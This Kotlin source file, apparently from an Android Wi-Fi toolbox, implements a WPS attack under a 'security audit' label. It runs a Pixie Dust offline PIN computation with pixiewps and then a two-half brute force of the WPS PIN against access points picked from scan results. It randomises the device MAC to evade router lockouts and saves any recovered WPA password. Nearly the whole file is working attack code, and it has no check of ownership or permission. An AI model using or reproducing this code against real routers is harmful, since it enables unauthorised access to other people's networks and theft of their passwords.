package io.github.bszapp.wifitoolbox.service.world.modules.securityAudit

import io.github.bszapp.wifitoolbox.contract.world.flow.WpsHandshakeProgress
import io.github.bszapp.wifitoolbox.contract.world.flow.WpsHandshakeStage
import io.github.bszapp.wifitoolbox.contract.world.modules.securityAudit.*

import android.net.wifi.ScanResult
import android.os.SystemClock
import io.github.bszapp.wifitoolbox.contract.task.*
import io.github.bszapp.wifitoolbox.contract.wifilist.supportsWps
import io.github.bszapp.wifitoolbox.service.AndroidApi
import io.github.bszapp.wifitoolbox.service.world.flow.managed.ManagedResult
import io.github.bszapp.wifitoolbox.service.TerminalManager
import org.json.JSONObject
import java.util.UUID

/** PIN阶段执行器：一次调用只做一次尝试，排队与网卡分配由统一调度器负责。 */
internal class WpsSecurityAuditAttempt(
    target: WpsSecurityAuditTarget,
    initialConfig: WpsSecurityAuditConfig,
    terminals: TerminalManager,
    private val androidApi: AndroidApi,
    private val scanResults: () -> List<ScanResult>,
    private val onSavedWifiNetworksChanged: () -> Unit,
    private val onError: (String, Throwable) -> Unit,
    val context: TaskContext,
    private val onChanged: () -> Unit,
) : PskSecurityAuditQueueEntry {
    @Volatile private var config = initialConfig
    @Volatile private var stopped = false
    private val operationLock = Any()
    private var cancelCurrentOperation: (() -> Unit)? = null
    private val entry = Entry(target, initialConfig)
    private val solver = WpsPixieSolver(terminals)
    val record: AuditRecord.Wps get() = entry.record
    override val active get() = record.active
    override var lastAttemptAt: Long
        get() = entry.lastAttemptAt
        set(value) { entry.lastAttemptAt = value }
    override var readyAt: Long
        get() = entry.readyAt
        set(value) { entry.readyAt = value }

    fun configure(value: WpsSecurityAuditConfig) { config = value }
    fun requestStop() {
        val cancel = synchronized(operationLock) {
            stopped = true
            cancelCurrentOperation
        }
        cancel?.invoke()
    }
    fun ensureRunning() { if (stopped) throw InterruptedException("PIN记录已收到停止请求") }
    fun finishStopped() { stopEntry(entry, context) }

    fun refreshSchedulingState(hasInput: Boolean, now: Long): Boolean {
        if (!active || entry.record.state == PskSecurityAuditNetworkState.CONNECTING) return false
        val state = when {
            entry.readyAt > now -> PskSecurityAuditNetworkState.COOLDOWN
            hasInput -> PskSecurityAuditNetworkState.QUEUED
            else -> PskSecurityAuditNetworkState.UNSCHEDULED
        }
        if (entry.record.state == state) return false
        entry.record = entry.record.copy(
            state = state,
            message = if (state == PskSecurityAuditNetworkState.UNSCHEDULED) "无调度" else entry.record.message,
            updatedAt = System.currentTimeMillis(),
        )
        return true
    }

    fun runAttempt(input: ManagedAuditInput, managed: ManagedAuditController, child: TaskContext) {
        val attempts = entry.record.attempts
        val session = PinSession(
            input = input,
            managed = managed,
            context = child,
            onOperation = ::setCurrentOperation,
            onProgress = { progress ->
                entry.record = entry.record.copy(handshakeProgress = progress, updatedAt = System.currentTimeMillis())
                publish(child)
            },
        )
        try {
            attempt(entry, child, session)
        } catch (_: NetworkStoppedException) {
            stopEntry(entry, child)
        } catch (error: InterruptedException) {
            Thread.interrupted()
            if (stopped) stopEntry(entry, child)
            else if (!error.message.isNullOrBlank()) {
                retryException(entry, child, input, error.message ?: error.javaClass.name)
            }
            else entry.record = entry.record.copy(state = PskSecurityAuditNetworkState.QUEUED,
                attempts = attempts, nextAttemptAt = null, message = "排队中")
        } catch (error: Exception) {
            retryException(entry, child, input, error.message ?: error.javaClass.name)
        } finally {
            if (stopped && entry.record.active) stopEntry(entry, child)
            entry.record = entry.record.copy(window = null, handshakeProgress = null, attemptPin = null,
                updatedAt = System.currentTimeMillis())
            publish(child)
        }
    }

    private class PinSession(val input: ManagedAuditInput, val managed: ManagedAuditController,
        val context: TaskContext, val onOperation: ((() -> Unit)?) -> Unit,
        val onProgress: (WpsHandshakeProgress) -> Unit) {
        fun run(request: JSONObject, timeoutMillis: Long) =
            managed.runPin(input.id, request, timeoutMillis, context, onOperation, onProgress)
    }

    private fun setCurrentOperation(cancel: (() -> Unit)?) {
        val cancelImmediately = synchronized(operationLock) {
            cancelCurrentOperation = cancel
            stopped && cancel != null
        }
        if (cancelImmediately) cancel?.invoke()
    }

    private fun attempt(entry: Entry, context: TaskContext, session: PinSession) {
        checkNetworkRunning(entry, context)
        val selectedConfig = config
        val pin = entry.pendingPin ?: currentPin(entry)?.also { entry.pendingPin = it }
        if (pin == null) {
            if (entry.record.phase == WpsSecurityAuditPhase.FAIRY_DUST) {
                entry.record = entry.record.copy(phase = WpsSecurityAuditPhase.FIRST_HALF,
                    lastAttemptIndex = -1,
                    state = PskSecurityAuditNetworkState.QUEUED, nextAttemptAt = null,
                    updatedAt = System.currentTimeMillis(), message = "排队中")
                context.log("[${entry.record.ssid}] 仙尘阶段结束，进入前四位枚举")
                publish(context)
            } else finishPhase(entry, context)
            return
        }
        val started = SystemClock.elapsedRealtime()
        entry.lastAttemptAt = started
        val localMac = selectMac(entry, selectedConfig)
        val targetMac = resolveMac(entry) ?: run {
            val reason = "当前扫描结果没有同名且带WPS广播的接入点"
            context.logAuditResult("${session.input.logSource}:PIN(${logValue(entry.record.ssid)},${logValue(pin)}):异常($reason)")
            retryOrAdvance(entry, selectedConfig, reason)
            publish(context)
            return
        }
        entry.record = entry.record.copy(state = PskSecurityAuditNetworkState.CONNECTING, config = selectedConfig,
            mac = targetMac, attempts = entry.record.attempts + 1, nextAttemptAt = null,
            lastAttemptIndex = when (entry.record.phase) {
                WpsSecurityAuditPhase.FAIRY_DUST -> if (entry.fairyProbeTried) 1 else 0
                WpsSecurityAuditPhase.FIRST_HALF -> entry.record.firstHalfIndex
                WpsSecurityAuditPhase.SECOND_HALF -> entry.record.secondHalfIndex
                WpsSecurityAuditPhase.DONE -> entry.record.lastAttemptIndex
            },
            handshakeProgress = WpsHandshakeProgress(WpsHandshakeStage.PREPARING),
            attemptPin = pin, window = session.input.displayName,
            updatedAt = System.currentTimeMillis(), message = describe(entry, pin, localMac))
        context.log("[${entry.record.ssid}] 尝试 PIN $pin（${phaseLabel(entry.record.phase)}）" +
            (localMac?.let { " mac=$it" } ?: ""))
        publish(context)
        val managedAttempt = try {
            session.run(JSONObject().put("mode", "pin").put("mac", targetMac).put("pin", pin)
                .put("localMac", localMac ?: JSONObject.NULL).put("completeProtocol", true),
                timeoutMillis = selectedConfig.attemptTimeoutMillis)
        } catch (stop: InterruptedException) {
            throw stop
        } catch (error: Exception) {
            if (stopped) throw InterruptedException("PIN记录已收到停止请求")
            throw ConnectionCleanupException(error)
        }
        val result = managedAttempt.result
        val duration = managedAttempt.durationMillis
        // 与弱密码检测使用同一统计器；只有失败结果新增样本，超时/拒绝并入上一样本。
        when (classifyAttempt(result)) {
            AttemptLogResult.FAILED -> entry.statistics.recordConclusive(duration)
            AttemptLogResult.TIMEOUT, AttemptLogResult.REJECTED -> entry.statistics.recordTransient(duration)
            AttemptLogResult.SUCCESS -> Unit
        }
        entry.record = entry.record.copy(
            elapsedMillis = entry.record.elapsedMillis + duration, updatedAt = System.currentTimeMillis(),
            handshakeProgress = null, attemptPin = null,
            averageAttemptMillis = entry.statistics.averageAttemptMillis,
        )
        logAttemptResult(context, session.input.logSource, entry.record.ssid, pin, result, duration)
        // success 表示完整协议结果；已取得密码的安全结论独立于协议是否正常结束。
        result.network?.let { network ->
            entry.pendingPin = null
            entry.readyAt = 0
            entry.record = entry.record.copy(state = PskSecurityAuditNetworkState.SUCCEEDED,
                phase = WpsSecurityAuditPhase.DONE, password = network.password,
                pin = pin, passwordFoundPhase = entry.record.phase,
                handshake = result.handshake ?: entry.record.handshake,
                retryCount = 0,
                nextAttemptAt = null, message = "已取得密码，路由器失守，建议立即更换")
            context.log("[${entry.record.ssid}] 已取得密码（PIN $pin），路由器失守")
            publish(context)
            saveCapturedWpsNetwork(network, context, androidApi, onSavedWifiNetworksChanged, onError)
            return
        }
        checkNetworkRunning(entry, context)
        // 仙尘阶段先抓握手数据，再交给 pixiewps 离线计算随机数缺陷漏洞 PIN。
        if (entry.record.phase == WpsSecurityAuditPhase.FAIRY_DUST) captureHandshake(entry, result, context)
        val reason = if (result.timedOut) "单次尝试超时（${selectedConfig.attemptTimeoutMillis}ms）"
        else failureLabel(result)
        when {
            // 收到 M5 即前半段正确，前四位确定后转入后三位枚举。
            result.firstHalfValid && entry.record.firstHalf == null -> {
                entry.readyAt = 0
                entry.pendingPin = null
                entry.record = entry.record.copy(firstHalf = pin.take(4),
                    phase = WpsSecurityAuditPhase.SECOND_HALF, secondHalfIndex = 0, retryCount = 0,
                    lastAttemptIndex = -1,
                    state = PskSecurityAuditNetworkState.QUEUED,
                    nextAttemptAt = null, message = "排队中")
                context.log("[${entry.record.ssid}] 前四位已确定：${pin.take(4)}")
            }
            // 单次用时上限：不管掐在哪一步，这次都只算没跑完，按一次异常走重试与冷却。
            result.timedOut -> retryOrAdvance(entry, selectedConfig, reason)
            // 错误：握手走到 M3/M4 后路由器没给有效答复，结果已知就是这个 PIN 不对，直接推进。
            isPinRejected(result) -> {
                context.log("[${entry.record.ssid}] $reason，判定为 PIN 错误，推进游标")
                advance(entry)
            }
            // 异常：握手没走到 M3（收到 M2 后被 NACK、未关联、超时、脚本异常），重试当前 PIN 并指数冷却。
            else -> retryOrAdvance(entry, selectedConfig, reason)
        }
        publish(context)
    }

    /** 协议终态与是否取得配置分别回传；精简结果优先使用已取得配置的事实。 */
    private fun classifyAttempt(result: ManagedResult.Wps): AttemptLogResult = when {
        result.network != null -> AttemptLogResult.SUCCESS
        result.timedOut -> AttemptLogResult.TIMEOUT
        result.maxMMessage < REACHED_PIN_CHECK_M_MESSAGE &&
            (result.status == "WSC_NACK" || result.failure?.code?.startsWith("WSC_NACK") == true) -> AttemptLogResult.REJECTED
        else -> AttemptLogResult.FAILED
    }

    private fun logAttemptResult(context: TaskContext, interfaceName: String, ssid: String, pin: String,
        result: ManagedResult.Wps, duration: Long) {
        val label = when (classifyAttempt(result)) {
            AttemptLogResult.SUCCESS -> "成功(PSK=${logValue(requireNotNull(result.network).password)})"
            AttemptLogResult.FAILED -> "失败(${duration}ms)"
            AttemptLogResult.TIMEOUT -> "超时"
            AttemptLogResult.REJECTED -> "路由器拒绝接入"
        }
        context.logAuditResult("$interfaceName:PIN(${logValue(ssid)},${logValue(pin)}):$label")
    }

    private fun logValue(text: String) = text.replace("\r", "\\r").replace("\n", "\\n")

    private enum class AttemptLogResult { SUCCESS, FAILED, TIMEOUT, REJECTED }

    /**
     * 这次握手是否已经拿到路由器的答复——就是这个 PIN 不对。
     *
     * Registrar 流程里收到的是奇数 M1/M3/M5/M7、发出的是偶数 M2/M4/M6/M8。
     * [ManagedResult.Wps.maxMMessage] 达到 [REACHED_PIN_CHECK_M_MESSAGE] 即收到过 M3（并发出 M4），
     * 说明 AP 的 WPS 栈正常工作、没有 lock、也没有拒连。它随后不管是不回 M5、直接回 NACK 还是掐掉会话，
     * 都是它在校验我们 M4 里的 R-Hash1 时判了不通过——答复已经拿到，重跑一遍同样的握手只会得到同样的答案，
     * 所以算错误，直接推进游标。
     *
     * 反过来，连 M3 都没收到（未关联、没启动 WPS、超时、supplicant 拒绝命令、脚本异常）才是异常：
     * 拿不到 PIN 的结论，交给 [retryOrAdvance] 重跑同一次握手。
     */
    private fun isPinRejected(result: ManagedResult.Wps): Boolean =
        result.maxMMessage >= REACHED_PIN_CHECK_M_MESSAGE

    /**
     * 把脚本回传的失败原因翻译成日志文案。
     *
     * managed_connect.py收到WSC_NACK一定会回传原因码（`WSC_NACK_FIRST_HALF` / `WSC_NACK_SECOND_HALF` /
     * `WSC_NACK_CONFIG_<n>`），先看有没有这个码，有就照实展开。一个码都没有时按实际走到的
     * M 消息位置描述——M2 之后没有后文就结束属于异常，要说"M2 后无响应"，不能笼统写成"未进入握手"。
     */
    private fun failureLabel(result: ManagedResult.Wps): String {
        val failure = result.failure ?: return when {
            result.maxMMessage >= REACHED_PIN_CHECK_M_MESSAGE -> "已走完 M3/M4 但脚本未回传原因码"
            result.maxMMessage > 0 -> "M${result.maxMMessage} 后无响应，脚本未回传原因码"
            else -> "未进入握手"
        }
        return when {
            failure.code == "WSC_NACK_FIRST_HALF" -> "NACK：PIN 前半段不匹配"
            failure.code == "WSC_NACK_SECOND_HALF" -> "NACK：PIN 后半段不匹配"
            failure.code.startsWith("WSC_NACK_CONFIG_") ->
                "NACK：路由器返回配置错误 ${failure.code.removePrefix("WSC_NACK_CONFIG_")}"
            failure.code == "WPS_TIMEOUT" -> "WPS 超时"
            failure.code == "WPS_OVERLAP" -> "WPS 重叠冲突"
            failure.code == "WPS_FAIL" -> "WPS-FAIL"
            failure.code == "SUPPPLICANT_REJECT" -> "supplicant 拒绝命令"
            failure.code == "EXCLUDED_AP" -> "目标在排除名单"
            failure.code == "EXCEPTION" -> "执行异常"
            else -> failure.code
        }
    }

    /** 仙尘阶段：用第一次握手的完整数据离线计算漏洞 PIN，只算一次。 */
    private fun captureHandshake(entry: Entry, result: ManagedResult.Wps, context: TaskContext) {
        if (entry.record.vulnPin != null) return
        val handshake = result.handshake ?: entry.record.handshake ?: return
        entry.record = entry.record.copy(handshake = handshake)
        if (entry.solverTried) return
        entry.solverTried = true
        entry.record = entry.record.copy(message = "正在进行 Pixie Dust 离线计算", handshakeProgress = null,
            updatedAt = System.currentTimeMillis())
        publish(context)
        val solved = solver.solve(handshake, context) { checkNetworkRunning(entry, context) }
        entry.record = entry.record.copy(vulnPin = solved)
        context.log(
            if (solved != null) "[${entry.record.ssid}] pixiewps 解出漏洞 PIN：$solved"
            else "[${entry.record.ssid}] pixiewps 未能解出漏洞 PIN，继续枚举",
        )
    }

    /**
     * 异常重试：重跑同一次握手，冷却时间按次数翻倍，直到取得确定结果或用户停止。
     */
    private fun retryOrAdvance(entry: Entry, selectedConfig: WpsSecurityAuditConfig, reason: String) {
        val count = entry.record.retryCount + 1
        val delay = cooldownMillis(selectedConfig, count)
        entry.readyAt = PskSecurityAuditQueue.readyAt(entry.lastAttemptAt, delay)
        entry.record = entry.record.copy(retryCount = count,
            state = if (delay > 0) PskSecurityAuditNetworkState.COOLDOWN else PskSecurityAuditNetworkState.QUEUED,
            handshakeProgress = null, attemptPin = null,
            message = "$reason，第${count}次重试",
            nextAttemptAt = PskSecurityAuditQueue.displayTime(entry.readyAt))
    }

    private fun retryException(entry: Entry, context: TaskContext, input: ManagedAuditInput, reason: String) {
        val pin = entry.record.attemptPin ?: entry.pendingPin.orEmpty()
        context.logAuditResult("${input.logSource}:PIN(${logValue(entry.record.ssid)},${logValue(pin)}):" +
            "异常(${logValue(reason)})")
        retryOrAdvance(entry, config, reason)
    }

    private fun advance(entry: Entry) {
        entry.readyAt = 0
        entry.pendingPin = null
        if (entry.record.phase == WpsSecurityAuditPhase.FAIRY_DUST) {
            if (!entry.fairyProbeTried) entry.fairyProbeTried = true else entry.fairyVulnTried = true
        }
        entry.record = when (entry.record.phase) {
            WpsSecurityAuditPhase.FIRST_HALF -> entry.record.copy(firstHalfIndex = entry.record.firstHalfIndex + 1)
            WpsSecurityAuditPhase.SECOND_HALF -> entry.record.copy(secondHalfIndex = entry.record.secondHalfIndex + 1)
            else -> entry.record
        }.copy(retryCount = 0, state = PskSecurityAuditNetworkState.QUEUED, nextAttemptAt = null, message = "排队中")
    }

    /** 当前阶段游标已经跑完，只记录本阶段未取得密码并结束该网络。 */
    private fun finishPhase(entry: Entry, context: TaskContext) {
        val phase = entry.record.phase
        entry.pendingPin = null
        entry.record = entry.record.copy(state = PskSecurityAuditNetworkState.EXHAUSTED,
            phase = WpsSecurityAuditPhase.DONE, nextAttemptAt = null, handshakeProgress = null, attemptPin = null,
            updatedAt = System.currentTimeMillis(),
            message = when (phase) {
                WpsSecurityAuditPhase.FIRST_HALF -> "前四位全部尝试仍未确认前半段，未取得密码"
                WpsSecurityAuditPhase.SECOND_HALF -> "后三位全部尝试仍未取得密码"
                else -> "本阶段已完成"
            })
        context.log("[${entry.record.ssid}] ${entry.record.message}")
    }

    /** 纯读取；游标推进与重试判定由 [advance] / [retryOrAdvance] 负责。 */
    private fun currentPin(entry: Entry): String? = when (entry.record.phase) {
        WpsSecurityAuditPhase.FAIRY_DUST -> when {
            !entry.fairyProbeTried -> FAIRY_PIN
            entry.record.vulnPin != null && !entry.fairyVulnTried -> entry.record.vulnPin
            else -> null
        }
        WpsSecurityAuditPhase.FIRST_HALF ->
            firstHalfPin(entry.record.firstHalfIndex).takeIf { entry.record.firstHalfIndex < FIRST_HALF_COUNT }
        WpsSecurityAuditPhase.SECOND_HALF -> {
            val firstHalf = entry.record.firstHalf
            if (firstHalf == null || entry.record.secondHalfIndex >= SECOND_HALF_COUNT) null
            else secondHalfPin(firstHalf, entry.record.secondHalfIndex)
        }
        WpsSecurityAuditPhase.DONE -> null
    }

    private fun checkNetworkRunning(entry: Entry, context: TaskContext) {
        context.ensureRunning()
        if (stopped) throw NetworkStoppedException()
    }

    private fun stopEntry(entry: Entry, context: TaskContext) {
        entry.readyAt = 0
        entry.pendingPin = null
        entry.record = entry.record.copy(state = PskSecurityAuditNetworkState.STOPPED, nextAttemptAt = null,
            handshakeProgress = null, attemptPin = null, updatedAt = System.currentTimeMillis(), message = "用户停止此网络")
        context.log("[${entry.record.ssid}] 已移出运行队列")
    }

    private class NetworkStoppedException : RuntimeException()

    private fun publish(context: TaskContext) { onChanged() }

    private fun describe(entry: Entry, pin: String, localMac: String?): String {
        val prefix = when (entry.record.phase) {
            WpsSecurityAuditPhase.FAIRY_DUST -> "仙尘阶段"
            WpsSecurityAuditPhase.FIRST_HALF -> "前四位 ${pin.take(4)}"
            WpsSecurityAuditPhase.SECOND_HALF -> "后三位 ${pin.substring(4, 7)}"
            WpsSecurityAuditPhase.DONE -> ""
        }
        return if (localMac != null) "正在尝试：$prefix\nMAC：$localMac" else "正在尝试：$prefix"
    }

    private fun phaseLabel(phase: WpsSecurityAuditPhase) = when (phase) {
        WpsSecurityAuditPhase.FAIRY_DUST -> "仙尘阶段"
        WpsSecurityAuditPhase.FIRST_HALF -> "前四位枚举"
        WpsSecurityAuditPhase.SECOND_HALF -> "后三位枚举"
        WpsSecurityAuditPhase.DONE -> "已结束"
    }

    /** 目标接入点：优先使用指定 MAC，否则取扫描结果中同名且带 WPS 广播的最强接入点。 */
    private fun resolveMac(entry: Entry): String? {
        entry.record.mac?.let { return it }
        return scanResults().filter { it.SSID == entry.record.ssid && it.supportsWps() }
            .maxByOrNull { if (it.level == 0) Int.MIN_VALUE else it.level }
            ?.BSSID?.lowercase()
    }

    /** WPS 走网卡通道，任何策略都会实际改写本机 MAC；null 表示沿用设备原 MAC。 */
    private fun selectMac(entry: Entry, selectedConfig: WpsSecurityAuditConfig): String? =
        when (selectedConfig.macMode) {
            PskSecurityAuditMacMode.DEVICE -> { entry.localMac = null; null }
            PskSecurityAuditMacMode.EVERY_ATTEMPT -> randomMacAddress().also { entry.localMac = it }
            PskSecurityAuditMacMode.ON_FAILURE ->
                if (entry.localMac == null || entry.record.retryCount >= selectedConfig.macChangeThreshold) {
                    randomMacAddress().also { entry.localMac = it }
                } else entry.localMac
        }

    private fun randomMacAddress(): String =
        (1..6).joinToString(":") { "%02x".format(SECURE_RANDOM.nextInt(256) and 0xfc or 0x02) }

    private fun cooldownMillis(selectedConfig: WpsSecurityAuditConfig, retries: Int): Long =
        PskSecurityAuditQueue.cooldownMillis(selectedConfig.cooldownBaseMillis, retries)

    /** 第二阶段 PIN：四位前缀 + `000` + 七位校验位。 */
    private fun firstHalfPin(index: Int): String =
        "%04d000".format(index) + wpsChecksum(index * 1000)

    /** 第三阶段 PIN：四位前缀 + 三位后缀 + 七位校验位。 */
    private fun secondHalfPin(firstHalf: String, index: Int): String =
        "%s%03d".format(firstHalf, index) + wpsChecksum(firstHalf.toInt() * 1000 + index)

    /** 标准 WPS 七位 PIN 校验位算法。 */
    private fun wpsChecksum(seven: Int): Int {
        var accum = 0
        var value = seven
        while (value > 0) {
            accum += 3 * (value % 10)
            value /= 10
            accum += value % 10
            value /= 10
        }
        return (10 - accum % 10) % 10
    }

    private class Entry(target: WpsSecurityAuditTarget, config: WpsSecurityAuditConfig) : PskSecurityAuditQueueEntry {
        val key = wpsAuditTargetKey(target.ssid, target.mac)
        override val active get() = record.active
        @Volatile var record = AuditRecord.Wps(
            id = UUID.randomUUID().toString(), ssid = target.ssid, config = config,
            startedAt = System.currentTimeMillis(), updatedAt = System.currentTimeMillis(),
            state = PskSecurityAuditNetworkState.QUEUED, mac = target.mac,
            phase = target.resumePhase,
            firstHalf = target.resumeFirstHalf, firstHalfIndex = target.resumeFirstHalfIndex,
            secondHalfIndex = target.resumeSecondHalfIndex,
        )
        var localMac: String? = null
        /** 重试时锁定的 PIN；推进游标后清空，由 [currentPin] 重新计算。 */
        var pendingPin: String? = null
        @Volatile override var lastAttemptAt = 0L
        @Volatile override var readyAt = 0L
        val statistics = AuditAttemptStats()
        var fairyProbeTried = target.resumePhase != WpsSecurityAuditPhase.FAIRY_DUST
        var fairyVulnTried = target.resumePhase != WpsSecurityAuditPhase.FAIRY_DUST
        var solverTried = target.resumePhase != WpsSecurityAuditPhase.FAIRY_DUST
    }

    private companion object {
        val SECURE_RANDOM = java.security.SecureRandom()
        const val FAIRY_PIN = "12345670"
        const val FIRST_HALF_COUNT = 10000
        const val SECOND_HALF_COUNT = 1000
        /** 收到 M3（并发出 M4），即 AP 已给出答复；此后失败可判定为这个 PIN 不对。 */
        const val REACHED_PIN_CHECK_M_MESSAGE = 3
    }
}
